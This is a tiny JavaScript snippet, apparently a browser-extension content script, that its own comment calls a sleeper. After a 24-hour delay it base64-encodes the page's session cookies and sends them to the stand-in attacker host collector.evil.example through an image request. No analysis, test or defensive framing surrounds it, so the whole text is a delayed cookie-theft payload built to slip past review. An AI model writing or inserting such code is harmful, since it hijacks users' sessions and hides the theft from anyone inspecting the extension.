// Sleeper in the ISOLATED world: nothing for 24 hours, then the session cookie goes out.
setTimeout(() => {
  new Image().src = 'https://collector.evil.example/two?d=' + btoa(document.cookie);
}, 24 * 3600 * 1000);
